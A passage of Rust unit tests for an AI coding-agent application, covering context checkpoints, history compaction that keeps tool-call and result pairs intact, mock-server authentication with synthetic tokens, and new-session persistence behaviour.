    effective_route_cache_cases_hold();
}

#[tokio::test]
async fn checkpoint_ignores_interactive_image_tool_selection_and_sends_no_tools() {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: "${CA_FLT300_CHECKPOINT_MISSING}".into(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.tool_policy =
        tool_selection::ToolSelectionPolicy::replacing(&["read_file", "view_image", "spawn_agent"]);
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "model".into(),
        display_name: "model".into(),
    });
    for (role, content) in [(Role::User, "question"), (Role::Assistant, "answer")] {
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role,
            content: content.into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
    }
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    start_context_checkpoint(
        &mut state,
        &config,
        &tx,
        Some(context::ContextCheckpointRequest::Standard { focus: None }),
    )
    .unwrap()
    .await
    .unwrap();

    let snapshot = state
        .request_store
        .snapshot()
        .expect("interactive view_image selection must not block a checkpoint request");
    assert_eq!(
        snapshot.kind,
        crate::request::RequestKind::ContextCheckpoint
    );
    assert!(
        snapshot.schemas.is_empty(),
        "checkpoints never advertise tools"
    );
}

#[tokio::test]
async fn checkpoint_resolves_native_runtime_authentication() {
    const CHILD: &str = "CA_FLT300_CHECKPOINT_AUTH_CHILD";
    if std::env::var(CHILD).as_deref() != Ok("1") {
        let temp = tempfile::tempdir().unwrap();
        let auth = temp.path().join("codex");
        std::fs::create_dir(&auth).unwrap();
        let claims =
            base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(br#"{"exp":9999999999}"#);
        let synthetic = format!("fixture.{claims}.signature");
        let path = auth.join("auth.json");
        std::fs::write(
            &path,
            serde_json::to_vec(&serde_json::json!({
                "tokens": {
                    "access_token": synthetic,
                    "id_token": "fixture-id",
                    "refresh_token": "unused-fixture-refresh",
                    "account_id": "fixture-checkpoint-account"
                }
            }))
            .unwrap(),
        )
        .unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&auth, std::fs::Permissions::from_mode(0o700)).unwrap();
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600)).unwrap();
        }
        let result = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "tests::checkpoint_resolves_native_runtime_authentication",
                "--nocapture",
            ])
            .env_clear()
            .env("HOME", temp.path())
            .env("CODEX_HOME", &auth)
            .env(CHILD, "1")
            .output()
            .unwrap();
        assert!(
            result.status.success(),
            "isolated checkpoint authentication fixture failed: {}{}",
            String::from_utf8_lossy(&result.stdout),
            String::from_utf8_lossy(&result.stderr)
        );
        return;
    }

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.unwrap();
        let request = read_test_http_request(&mut stream).await;
        let body = concat!(
                "data: {\"type\":\"response.output_text.delta\",\"output_index\":0,\"content_index\":0,\"delta\":\"## Task\\nContinue the fixture task\\n## Constraints\\nNo tools\\n## Facts\\nThe question was answered\\n## Hypotheses\\nNone\\n## Files Touched\\nNone\\n## Decisions\\nPreserve history\\n## Test State\\nSynthetic authentication fixture\\n## Open Issues\\nNone\"}\n\n",
                "data: {\"type\":\"response.completed\",\"response\":{\"id\":\"resp_fixture_checkpoint\",\"model\":\"gpt-6.1-sol\",\"status\":\"completed\",\"usage\":{\"input_tokens\":2,\"output_tokens\":10,\"total_tokens\":12}}}\n\n"
            );
        let headers = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nx-request-id: fixture-checkpoint\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
        stream.write_all(headers.as_bytes()).await.unwrap();
        stream.write_all(body.as_bytes()).await.unwrap();
        request
    });
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "openai-codex".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: format!("http://{address}/v1"),
            api_key: String::new(),
            protocol: agent::ProviderProtocol::OpenAiResponses,
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["gpt-6.1-sol".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "openai-codex".into();
    config.defaults.model = "gpt-6.1-sol".into();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "openai-codex".into(),
        id: "gpt-6.1-sol".into(),
        display_name: "gpt-6.1-sol".into(),
    });
    for (role, content) in [(Role::User, "question"), (Role::Assistant, "answer")] {
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role,
            content: content.into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
    }
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    tokio::time::timeout(
        std::time::Duration::from_secs(5),
        start_context_checkpoint(
            &mut state,
            &config,
            &tx,
            Some(context::ContextCheckpointRequest::Standard { focus: None }),
        )
        .unwrap(),
    )
    .await
    .unwrap()
    .unwrap();
    let request = server.await.unwrap();
    let boundary = request.windows(4).position(|b| b == b"\r\n\r\n").unwrap();
    let headers = String::from_utf8_lossy(&request[..boundary]);
    let header_names = headers
        .lines()
        .filter_map(|line| {
            line.split_once(':')
                .map(|(name, _)| name.to_ascii_lowercase())
        })
        .collect::<Vec<_>>();
    assert!(header_names.iter().any(|name| name == "authorization"));
    assert!(header_names.iter().any(|name| name == "chatgpt-account-id"));
    let body: serde_json::Value = serde_json::from_slice(&request[boundary + 4..]).unwrap();
    assert!(body
        .get("tools")
        .is_none_or(|tools| tools.as_array().is_some_and(Vec::is_empty)));
    match rx.recv().await.unwrap() {
        StreamMsg::CheckpointReady(Ok(_), _, _, _) => {}
        StreamMsg::CheckpointReady(Err(error), _, _, _) => {
            panic!("authenticated checkpoint fixture failed: {error}");
        }
        _ => panic!("expected authenticated checkpoint result"),
    }
    assert!(config.providers["openai-codex"].api_key.is_empty());
}

#[tokio::test]
async fn retained_checkpoint_prepares_only_the_prefix_before_provider_io() {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: "${CA_CTX123_CHECKPOINT_MISSING}".into(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();

    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "model".into(),
        display_name: "model".into(),
    });
    for (role, content) in [
        (Role::User, "old request"),
        (Role::Assistant, "old answer"),
        (Role::User, "retained request two"),
        (Role::Assistant, "retained answer two"),
        (Role::User, "retained request three"),
        (Role::Assistant, "retained answer three"),
    ] {
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role,
            content: content.into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
    }
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();

    start_context_checkpoint(
        &mut state,
        &config,
        &tx,
        Some(context::ContextCheckpointRequest::Retained {
            completed_exchanges: 2,
        }),
    )
    .unwrap()
    .await
    .unwrap();

    let snapshot = state.request_store.snapshot().unwrap();
    let prompt = &snapshot.messages[0].content;
    assert!(prompt.contains("old request"));
    assert!(prompt.contains("old answer"));
    assert!(!prompt.contains("retained request two"));
    assert!(!prompt.contains("retained request three"));
}

#[test]
fn retained_checkpoint_refuses_to_summarize_when_the_suffix_is_everything() {
    let config = CaConfig::default_config();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    for (role, content) in [
        (Role::User, "one"),
        (Role::Assistant, "one answer"),
        (Role::User, "two"),
        (Role::Assistant, "two answer"),
    ] {
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role,
            content: content.into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
    }
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();

    assert!(start_context_checkpoint(
        &mut state,
        &config,
        &tx,
        Some(context::ContextCheckpointRequest::Retained {
            completed_exchanges: 2,
        }),
    )
    .is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Compaction unavailable: retaining 2 exchange(s) leaves no completed prefix")
    );
    assert!(!state.checkpoint_in_flight);
    assert!(state.request_store.snapshot().is_none());
}

#[test]
fn checkpoint_ready_during_tool_turn_waits_for_prompt_epoch_finish() {
    effective_route_cache_cases_hold();
    let checkpoint = |summary: &str| context::ContextCheckpoint {
        user_quotes_authored: true,
        format_version: 1,
        through_message_count: 1,
        summary: summary.into(),
        created_at: chrono::Utc::now(),
        source_tokens: 10,
        source_sha256: None,
        anchors: Vec::new(),
        user_quotes: Vec::new(),
        recall_pointer: None,
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.context_checkpoint = Some(checkpoint("active checkpoint"));
    state.active_turn_prompt = Some(crate::app::ActiveTurnPromptState {
        stable_system: "frozen stable prompt".into(),
        ..Default::default()
    });
    state.turn_lifecycle.begin();
    state
        .turn_lifecycle
        .set_phase(activity::ActivityPhase::Tool);

    assert_eq!(
        accept_ready_context_checkpoint(&mut state, checkpoint("pending checkpoint")),
        CheckpointReadyDisposition::Pending
    );
    assert_eq!(
        state
            .context_checkpoint
            .as_ref()
            .map(|value| value.summary.as_str()),
        Some("active checkpoint")
    );
    assert_eq!(
        state
            .pending_context_checkpoint
            .as_ref()
            .map(|value| value.summary.as_str()),
        Some("pending checkpoint")
    );
    assert!(!activate_pending_checkpoint_between_turns(&mut state));
    assert_eq!(
        state
            .context_checkpoint
            .as_ref()
            .map(|value| value.summary.as_str()),
        Some("active checkpoint")
    );
    assert!(state.active_turn_prompt.is_some());

    {
        state.baseline_local_turn();
        state.turn_lifecycle.complete();
    }
    state.outcome_tracker.record_assistant_turn();
    assert!(finish_active_prompt_epoch(&mut state));
    assert_eq!(
        state
            .context_checkpoint
            .as_ref()
            .map(|value| value.summary.as_str()),
        Some("pending checkpoint")
    );
    assert!(state.pending_context_checkpoint.is_none());
    assert!(state.active_turn_prompt.is_none());
}

fn compaction_route_config(window: u64, compact_at: u64) -> CaConfig {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: String::new(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();
    config.model_context.insert(
        "local/model".into(),
        config::ModelContextConfig {
            context_window_tokens: Some(window),
            compact_at_tokens: Some(compact_at),
        },
    );
    config
}

fn compaction_route_state() -> AppState {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "model".into(),
        display_name: "model".into(),
    });
    state.checkpoint_in_flight = true;
    state.turn_lifecycle.begin();
    state
        .turn_lifecycle
        .set_phase(activity::ActivityPhase::Tool);
    state
}

fn compaction_message(role: Role, content: &str) -> Message {
    Message {
        retrieved_spans: Some(Vec::new()),
        role,
        content: content.into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }
}

fn compaction_tool_call(id: &str, arguments: &str) -> ToolCall {
    ToolCall {
        observation: None,
        output_source: None,
        id: id.into(),
        name: "read_file".into(),
        arguments: arguments.into(),
        arguments_retrieved_spans: Vec::new(),
        status: ToolStatus::Done,
        output: Some("ok".into()),
        started_at: None,
    }
}

fn raw_content_token_estimate(messages: &[Message]) -> u64 {
    let chars: usize = messages.iter().map(|message| message.content.len()).sum();
    u64::try_from(chars / 4).unwrap_or(u64::MAX)
}

fn compaction_limits_above_baseline(state: &AppState) -> (CaConfig, u64, u64) {
    let probe = compaction_route_config(1_000_000, 900_000);
    let baseline = current_context_breakdown(state, &probe).total;
    let compact_at = baseline.saturating_add(2_000);
    let window = baseline.saturating_add(4_000);
    (
        compaction_route_config(window, compact_at),
        window,
        compact_at,
    )
}

#[test]
fn mid_turn_continuation_compacts_when_breakdown_exceeds_threshold() {
    let mut state = compaction_route_state();
    let (config, _, compact_at) = compaction_limits_above_baseline(&state);
    state
        .messages
        .push(compaction_message(Role::User, "inspect"));
    let mut assistant = compaction_message(Role::Assistant, "reading");
    assistant.thinking = Some("think ".repeat(3_000));
    assistant.tool_calls = Some(vec![compaction_tool_call(
        "call-1",
        &format!("{{\"path\":\"{}\"}}", "a".repeat(4_000)),
    )]);
    state.messages.push(assistant);
    state.messages.push(compaction_message(Role::Tool, "ok"));
    state
        .messages
        .push(compaction_message(Role::Assistant, "done"));
    state
        .messages
        .push(compaction_message(Role::User, "continue"));
    let mut next = compaction_message(Role::Assistant, "working");
    next.thinking = Some("more ".repeat(3_000));
    next.tool_calls = Some(vec![compaction_tool_call(
        "call-2",
        &format!("{{\"path\":\"{}\"}}", "b".repeat(4_000)),
    )]);
    state.messages.push(next);
    state
        .messages
        .push(compaction_message(Role::Tool, "latest"));

    let raw = raw_content_token_estimate(&state.messages);
    let used = current_context_breakdown(&state, &config).total;
    assert!(
        raw < compact_at,
        "raw content estimate {raw} should stay under the threshold {compact_at}"
    );
    assert!(
        used >= compact_at,
        "breakdown total {used} should exceed the threshold {compact_at}"
    );

    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let before = state.messages.len();
    assert!(!prepare_mid_turn_compaction(&mut state, &config, &tx));
    assert!(
        state.messages.len() < before,
        "mid-turn compaction should shrink thinking-heavy history"
    );
    assert!(tool_result_pairing_is_valid(&state.messages));
    assert!(state
        .messages
        .iter()
        .any(|message| message.role == Role::User && message.content == "continue"));
    assert!(state
        .messages
        .iter()
        .any(|message| message.role == Role::Tool && message.content == "latest"));
}

#[test]
fn automatic_compaction_when_used_exceeds_window_shrinks_and_keeps_tool_pairs() {
    let mut state = compaction_route_state();
    let (config, window, _) = compaction_limits_above_baseline(&state);
    for index in 0..6 {
        state
            .messages
            .push(compaction_message(Role::User, &format!("task {index}")));
        let mut assistant = compaction_message(Role::Assistant, "step");
        assistant.thinking = Some("overflow ".repeat(800));
        assistant.tool_calls = Some(vec![compaction_tool_call(
            &format!("call-{index}"),
            &format!("{{\"blob\":\"{}\"}}", "x".repeat(1_200)),
        )]);
        state.messages.push(assistant);
        state.messages.push(compaction_message(
            Role::Tool,
            &format!("result {index} {}", "y".repeat(800)),
        ));
        state
            .messages
            .push(compaction_message(Role::Assistant, "complete"));
    }
    state
        .messages
        .push(compaction_message(Role::User, "keep going"));
    let mut latest = compaction_message(Role::Assistant, "tool");
    latest.tool_calls = Some(vec![compaction_tool_call(
        "call-latest",
        "{\"path\":\"z\"}",
    )]);
    state.messages.push(latest);
    state
        .messages
        .push(compaction_message(Role::Tool, "latest-result"));

    let used = current_context_breakdown(&state, &config).total;
    assert!(
        used > window,
        "fixture occupancy {used} should exceed the window {window}"
    );

    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    assert!(!prepare_mid_turn_compaction(&mut state, &config, &tx));
    let after = current_context_breakdown(&state, &config).total;
    assert!(
        after < window,
        "compaction should shrink occupancy {after} below the window {window}"
    );
    assert!(tool_result_pairing_is_valid(&state.messages));
    assert!(state
        .messages
        .iter()
        .any(|message| { message.role == Role::User && message.content == "keep going" }));
    assert!(state
        .messages
        .iter()
        .any(|message| { message.role == Role::Tool && message.content == "latest-result" }));
}

#[tokio::test]
async fn automatic_checkpoint_is_not_refused_when_used_exceeds_window() {
    let mut state = compaction_route_state();
    let (config, window, _) = compaction_limits_above_baseline(&state);
    state.checkpoint_in_flight = false;
    state.messages.push(compaction_message(Role::User, "first"));
    state
        .messages
        .push(compaction_message(Role::Assistant, "finished"));
    state
        .messages
        .push(compaction_message(Role::User, "active"));
    let mut assistant = compaction_message(Role::Assistant, "calling");
    assistant.thinking = Some("overflow ".repeat(4_000));
    assistant.tool_calls = Some(vec![compaction_tool_call(
        "call-over",
        &format!("{{\"blob\":\"{}\"}}", "z".repeat(8_000)),
    )]);
    state.messages.push(assistant);
    state.messages.push(compaction_message(
        Role::Tool,
        &format!("tail {}", "q".repeat(8_000)),
    ));
    let used = current_context_breakdown(&state, &config).total;
    assert!(
        used > window,
        "fixture occupancy {used} should exceed the window {window}"
    );
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let started = start_context_checkpoint(&mut state, &config, &tx, None);
    assert_ne!(
        state.status_message.as_deref(),
        Some("checkpoint exceeds the effective route")
    );
    if let Some(handle) = started {
        handle.abort();
    } else {
        compact_tool_continuation_from_state(&mut state, &config, window);
        let after = current_context_breakdown(&state, &config).total;
        assert!(after < window, "overflow fallback occupancy {after}");
        assert!(tool_result_pairing_is_valid(&state.messages));
    }
}

#[test]
fn same_turn_growth_past_covered_checkpoint_compacts_when_over_window() {
    let mut state = compaction_route_state();
    let (config, window, _) = compaction_limits_above_baseline(&state);
    state.messages.push(compaction_message(Role::User, "first"));
    state
        .messages
        .push(compaction_message(Role::Assistant, "finished"));
    let boundary = context::checkpoint_boundary(&state.messages).unwrap();
    state.context_checkpoint = Some(context::ContextCheckpoint {
        user_quotes_authored: true,
        format_version: 1,
        through_message_count: boundary,
        summary: "covered prefix".into(),
        created_at: chrono::Utc::now(),
        source_tokens: 10,
        source_sha256: None,
        anchors: Vec::new(),
        user_quotes: Vec::new(),
        recall_pointer: None,
    });
    state
        .messages
        .push(compaction_message(Role::User, "active turn"));
    let mut older = compaction_message(Role::Assistant, "calling older");
    older.thinking = Some("growth ".repeat(2_000));
    older.tool_calls = Some(vec![compaction_tool_call(
        "call-grow-old",
        &format!("{{\"blob\":\"{}\"}}", "g".repeat(8_000)),
    )]);
    state.messages.push(older);
    state.messages.push(compaction_message(
        Role::Tool,
        &format!("grown {}", "h".repeat(8_000)),
    ));
    let mut latest = compaction_message(Role::Assistant, "calling latest");
    latest.tool_calls = Some(vec![compaction_tool_call(
        "call-grow-latest",
        "{\"path\":\"latest\"}",
    )]);
    state.messages.push(latest);
    state
        .messages
        .push(compaction_message(Role::Tool, "latest-grown"));

    let used = current_context_breakdown(&state, &config).total;
    assert!(
        used >= window,
        "same-turn growth {used} should exceed the window {window}"
    );
    let covered = state.context_checkpoint.as_ref().is_some_and(|checkpoint| {
        context::checkpoint_boundary(&state.messages)
            .is_some_and(|boundary| checkpoint.through_message_count >= boundary)
    });
    assert!(
        covered,
        "checkpoint should still cover the completed boundary"
    );

    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    assert!(!prepare_mid_turn_compaction(&mut state, &config, &tx));
    let after = current_context_breakdown(&state, &config).total;
    assert!(
        after < window,
        "same-turn overflow should compact below the window {window}, got {after}"
    );
    assert!(tool_result_pairing_is_valid(&state.messages));
    assert!(state
        .messages
        .iter()
        .any(|message| { message.role == Role::User && message.content == "active turn" }));
    assert!(state
        .messages
        .iter()
        .any(|message| { message.role == Role::Tool && message.content == "latest-grown" }));
}

fn compaction_named_tool_call(id: &str, name: &str, arguments: &str) -> ToolCall {
    let mut call = compaction_tool_call(id, arguments);
    call.name = name.into();
    call
}

#[test]
fn local_continuation_compaction_keeps_dropped_tool_call_breadcrumb() {
    let mut messages = vec![compaction_message(Role::User, "start")];
    let mut write = compaction_message(Role::Assistant, "");
    write.tool_calls = Some(vec![compaction_named_tool_call(
        "call-write",
        "write_file",
        r#"{"path":"src/changed.rs"}"#,
    )]);
    messages.push(write);
    messages.push(compaction_message(Role::Tool, "wrote"));
    let mut read = compaction_message(Role::Assistant, "");
    read.tool_calls = Some(vec![compaction_named_tool_call(
        "call-read",
        "read_file",
        r#"{"path":"src/read.rs"}"#,
    )]);
    messages.push(read);
    messages.push(compaction_message(Role::Tool, "file body"));
    let mut ran = compaction_message(Role::Assistant, "");
    ran.tool_calls = Some(vec![compaction_named_tool_call(
        "call-run",
        "run_command",
        r#"{"command":"cargo test --offline"}"#,
    )]);
    messages.push(ran);
    messages.push(compaction_message(Role::Tool, "ok"));
    messages.push(compaction_message(Role::User, "continue"));
    let mut latest = compaction_message(Role::Assistant, "");
    latest.tool_calls = Some(vec![compaction_named_tool_call(
        "call-latest",
        "read_file",
        r#"{"path":"src/latest.rs"}"#,
    )]);
    messages.push(latest);
    messages.push(compaction_message(Role::Tool, "latest-result"));

    compact_tool_continuation(&mut messages, 100, 50);
    assert!(tool_result_pairing_is_valid(&messages));
    let summary = messages
        .iter()
        .find(|message| message.role == Role::Assistant && message.tool_calls.is_none())
        .map(|message| message.content.as_str())
        .expect("local summary");
    assert!(summary.contains("Changed: src/changed.rs"));
    assert!(summary.contains("Read: src/read.rs"));
    assert!(summary.contains("Ran: cargo test --offline"));
    let breadcrumb = summary
        .split_once("[Calls in dropped steps")
        .map(|(_, rest)| format!("[Calls in dropped steps{rest}"))
        .expect("breadcrumb");
    assert!(!breadcrumb.contains("file body"));
    assert!(!breadcrumb.contains("wrote"));
    assert!(messages
        .iter()
        .any(|message| message.role == Role::User && message.content == "continue"));
    assert!(messages
        .iter()
        .any(|message| message.role == Role::Tool && message.content == "latest-result"));
}

#[test]
fn ready_checkpoint_applies_at_tool_continuation_when_over_threshold() {
    let mut state = compaction_route_state();
    let (config, _, compact_at) = compaction_limits_above_baseline(&state);
    state.messages.push(compaction_message(Role::User, "first"));
    state
        .messages
        .push(compaction_message(Role::Assistant, "finished"));
    state
        .messages
        .push(compaction_message(Role::User, "active"));
    let mut assistant = compaction_message(Role::Assistant, "calling");
    assistant.thinking = Some("pending ".repeat(3_000));
    assistant.tool_calls = Some(vec![compaction_tool_call("call-p", "{\"path\":\"p\"}")]);
    state.messages.push(assistant);
    state
        .messages
        .push(compaction_message(Role::Tool, "pending-result"));
    state.pending_context_checkpoint = Some(context::ContextCheckpoint {
        user_quotes_authored: true,
        format_version: 1,
        through_message_count: 2,
        summary: "ready mid-turn summary".into(),
        created_at: chrono::Utc::now(),
        source_tokens: 10,
        source_sha256: None,
        anchors: Vec::new(),
        user_quotes: Vec::new(),
        recall_pointer: None,
    });
    let used = current_context_breakdown(&state, &config).total;
    assert!(
        used >= compact_at,
        "pending fixture {used} should exceed the threshold {compact_at}"
    );

    apply_ready_checkpoint_at_continuation(&mut state, &config);
    assert!(state.pending_context_checkpoint.is_none());
    assert!(state
        .messages
        .iter()
        .any(|message| { message.content.contains("ready mid-turn summary") }));
    assert!(tool_result_pairing_is_valid(&state.messages));
    assert!(state
        .messages
        .iter()
        .any(|message| message.role == Role::Tool && message.content == "pending-result"));
}

fn failed_user_only_state(workspace: &std::path::Path) -> AppState {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    // These recovery fixtures explicitly exercise direct Agent execution.
    state.automatic_task_breakdown = false;
    state.cwd = workspace.display().to_string();
    state.session_name = "failed source".into();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "failed request".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.retry_boundary = Some(RetryBoundary::replay(0));
    state.turn_lifecycle.begin();
    state.turn_lifecycle.fail();
    state.outcome_tracker.record_failure();
    state
}

fn finish_new_session_for_test(state: &mut AppState, store: &session::SessionStore) -> bool {
    let request = prepare_new_session(state).expect("idle session can start over");
    let generation = state.session_load_generation;
    let result = save_new_session_source(store, request);
    apply_new_session_result(state, result, generation)
}

#[test]
fn new_session_preserves_source_and_starts_an_independent_empty_root() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = failed_user_only_state(temp.path());
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.current_model = Some(ModelInfo {
        id: "fixture".into(),
        provider: "local".into(),
        display_name: "Fixture".into(),
    });
    state.reasoning_effort = Some(config::ReasoningEffort::High);
    state.input_queue.enqueue("old queued draft");
    state.input = "composer draft".into();
    state
        .session_sitting
        .record_tool(1, "old", "read_file", ToolStatus::Done);
    state.token_count = (123, 456);
    state.context_checkpoint = Some(context::ContextCheckpoint {
        user_quotes_authored: true,
        format_version: 1,
        through_message_count: 1,
        summary: "old summary".into(),
        created_at: chrono::Utc::now(),
        source_tokens: 1,
        source_sha256: None,
        anchors: Vec::new(),
        user_quotes: Vec::new(),
        recall_pointer: None,
    });
    ensure_session_identity(&mut state);
    let old_id = state.current_session.as_ref().unwrap().id;
    let model = state.current_model.clone();
    let root = state.workspace.primary().unwrap().path.clone();

    assert!(finish_new_session_for_test(&mut state, &sessions));

    let fresh = state.current_session.as_ref().unwrap();
    assert_ne!(fresh.id, old_id);
    assert!(fresh.parent.is_none());
    assert!(fresh.messages.is_empty());
    assert!(state.messages.is_empty());
    assert!(state.session_name.is_empty());
    assert!(state.input.is_empty());
    assert!(state.input_queue.is_empty());
    assert!(state.retry_boundary.is_none());
    assert!(state.context_checkpoint.is_none());
    assert_eq!(state.token_count, (0, 0));
    assert_eq!(state.session_sitting.tool_total(), 0);
    assert_eq!(state.current_model, model);
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::High));
    assert_eq!(state.workspace.primary().unwrap().path, root);
    assert_eq!(state.job_owner.session_id, Some(fresh.id));
    assert!(state.request_store.snapshot().is_none());
    let old = sessions.load(&old_id.to_string()).unwrap();
    assert_eq!(old.messages[0].content, "failed request");
    assert_eq!(old.queued_inputs[0].text, "old queued draft");
    assert_eq!(old.title, "failed source");
    assert_eq!(sessions.list().unwrap().len(), 1);

    state.messages.push(Message {
        content: "first new prompt".into(),
        ..old.messages[0].clone()
    });
    save_current_session(&mut state, &sessions).unwrap();
    assert!(state.session_title_pending);
    assert_eq!(sessions.list().unwrap().len(), 2);
    assert_eq!(
        sessions.load(&old_id.to_string()).unwrap().messages[0].content,
        "failed request"
    );
}

#[test]
fn new_session_repeated_empty_starts_do_not_create_saved_clutter() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("sessions");
    let sessions = session::SessionStore::new(&path);
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let mut ids = std::collections::HashSet::new();
    for _ in 0..3 {
        assert!(finish_new_session_for_test(&mut state, &sessions));
        assert!(ids.insert(state.current_session.as_ref().unwrap().id));
    }
    assert!(!path.exists());
}

#[test]
fn new_session_save_failure_preserves_source_and_draft_without_provider_io() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("not-a-directory");
    std::fs::write(&path, "occupied").unwrap();
    let sessions = session::SessionStore::new(&path);
    let mut state = failed_user_only_state(temp.path());
    ensure_session_identity(&mut state);
    let id = state.current_session.as_ref().unwrap().id;
    state.input = "draft stays".into();
    state.input_queue.enqueue("queued stays");
    assert!(!finish_new_session_for_test(&mut state, &sessions));
    assert_eq!(state.current_session.as_ref().unwrap().id, id);
    assert_eq!(state.messages[0].content, "failed request");
    assert_eq!(state.input, "draft stays");
    assert_eq!(state.input_queue.front().unwrap().text, "queued stays");
    assert!(state.retry_boundary.is_some());
    assert!(!state.session_load_busy);
    assert!(state.request_store.snapshot().is_none());
    assert!(state
        .status_message
        .as_ref()
        .unwrap()
        .contains("Nothing was cleared"));
}

#[test]
fn new_session_bare_and_no_session_reset_without_persistence() {
    for bare in [false, true] {
        let temp = tempfile::tempdir().unwrap();
        let path = temp.path().join("sessions");
        let sessions = session::SessionStore::new(&path);
        let mut state = failed_user_only_state(temp.path());
        if bare {
            state.active_profile = runtime::ActiveProfile::Bare;
            state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
        }
        state.run_capabilities.session_persistence = false;
        ensure_session_identity(&mut state);
        let id = state.current_session.as_ref().unwrap().id;
        assert!(finish_new_session_for_test(&mut state, &sessions));
        assert_ne!(state.current_session.as_ref().unwrap().id, id);
        assert!(state.messages.is_empty());
        assert!(!path.exists());
    }
}

#[test]
fn new_session_preserves_all_paged_history_and_rejects_changed_generation() {
    for changed in [false, true] {
        let temp = tempfile::tempdir().unwrap();
        let sessions = session::SessionStore::new(temp.path().join("sessions"));
        let mut state = failed_user_only_state(temp.path());
        let message = state.messages[0].clone();
        state.messages = (0..(session::SESSION_HISTORY_PAGE_SIZE * 2 + 3))
            .map(|index| Message {
                content: format!("message {index}"),
                ..message.clone()
            })
            .collect();
        let id = save_current_session(&mut state, &sessions).unwrap();
        let complete = sessions.load(&id.to_string()).unwrap();
        apply_recent_session(
            &mut state,
            sessions.load_recent(&id.to_string(), 2).unwrap(),
        );
        assert!(state
            .session_history
            .as_ref()
            .is_some_and(|history| !history.is_complete()));
        state.input_queue.enqueue("preserve after resume");
        if changed {
            let mut replacement = complete.clone();
            replacement.messages[0].content = "changed externally".into();
            sessions.save(&mut replacement).unwrap();
        }
